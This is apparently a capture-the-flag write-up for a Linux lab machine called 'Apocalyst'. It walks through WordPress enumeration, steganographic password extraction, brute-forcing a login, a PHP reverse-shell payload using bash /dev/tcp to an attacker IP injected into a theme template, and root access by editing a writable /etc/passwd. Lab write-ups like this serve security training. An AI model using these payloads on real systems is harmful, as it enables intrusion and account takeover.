# Apocalyst

**Difficulty:** Medium | **OS:** Linux | **IP:** `192.168.10.46`

## Summary

**Apocalyst** is an easy-difficulty Linux machine that highlights risks associated with hidden web resources, steganographic data hiding, insecure WordPress theme editing, and overly permissive permissions on sensitive system files. Initial access is achieved by enumerating WordPress content to discover a valid user (`Falaraki`), building a custom wordlist from site text to locate a hidden resource containing a steganographically embedded password list, brute-forcing WordPress authentication, and injecting PHP code into a theme template (`404.php`). Privilege escalation to `root` is completed by identifying that `/etc/passwd` is world-writable or writable by the current context and adding a custom password hash for the `root` account.

## Reconnaissance

### Port Scanning (Nmap)
We begin by enumerating active TCP ports and identifying service versions:

- **22**: SSH (OpenSSH 7.2p2 (Ubuntu 4ubuntu2.2))
- **80**: HTTP (Apache httpd 2.4.18 (WordPress 4.8))

### Web & WordPress Enumeration

1) Visiting the WordPress installation reveals a valid username (`Falaraki`) mentioned on the site, confirmed via authentication feedback on `/wp-login.php`.
2) Standard directory enumeration and content analysis show thematic terminology across the application. Generating a custom wordlist using `cewl` and fuzzing paths uncovers a hidden resource (`Rightiousness`) containing an image file.
3) Inspecting the image with `steghide` reveals an embedded text file (`list.txt`) containing candidate passwords:

```
steghide info image.jpg
steghide extract -sf image.jpg
```

4) Running a targeted brute-force attack against the WordPress login using the extracted list recovers the credentials for `Falaraki`:

  - **Username:** `Falaraki`
  - **Password:** `Transclisiation`

## Exploitation (Initial Access)

### WordPress Theme Editor Code Execution
Authenticating to the WordPress administrative dashboard grants access to theme management features under **Appearance -> Editor**.

- **Vulnerability Mechanism:** Administrators with theme editing privileges can modify PHP template files directly within the active theme directory. When those templates are rendered by the web server, the injected PHP executes under the web server user context (`www-data`).
- **Execution:**
  1) Edit a template such as `404.php` to include a system command execution payload:

```
<?php
system("bash -c 'bash -i >& /dev/tcp/10.10.14.28/443 0>&1'");
?>
```

  2) Requesting a non-existent URL triggers the `404.php` template, executing the payload and establishing a reverse shell session.

## Privilege Escalation (Root Flag)

### Writable /etc/passwd Exploitation
Reviewing `wp-config.php` exposes local MySQL credentials (`root : Th3SoopaD00paPa5S!`) and database entries, while enumerating writable system files highlights a critical misconfiguration:

```
find / -writable 2>/dev/null | grep -vE "/var|/run|/dev|/tmp|/lib|/proc|/sys"
```

- Key Finding: `/etc/passwd` is writable.
- **Vulnerability Mechanism:** Historically, `/etc/passwd` stored password hashes directly in the second colon-separated field before shadow passwords (`/etc/shadow`) were introduced. If a valid password hash is placed in that field for `root` (replacing the x placeholder), authentication mechanisms that fall back or validate against /etc/passwd can authenticate using that hash.
- **Privilege Escalation Workflow:**
  1) Generate a password hash (e.g., via `openssl passwd`):

```
openssl passwd -1 password123
```
  2) Update the root entry in `/etc/passwd` to include the generated hash in place of `x`.
  3) Switch to root (`su root`) using the chosen password to obtain an elevated shell and read `root.txt`.
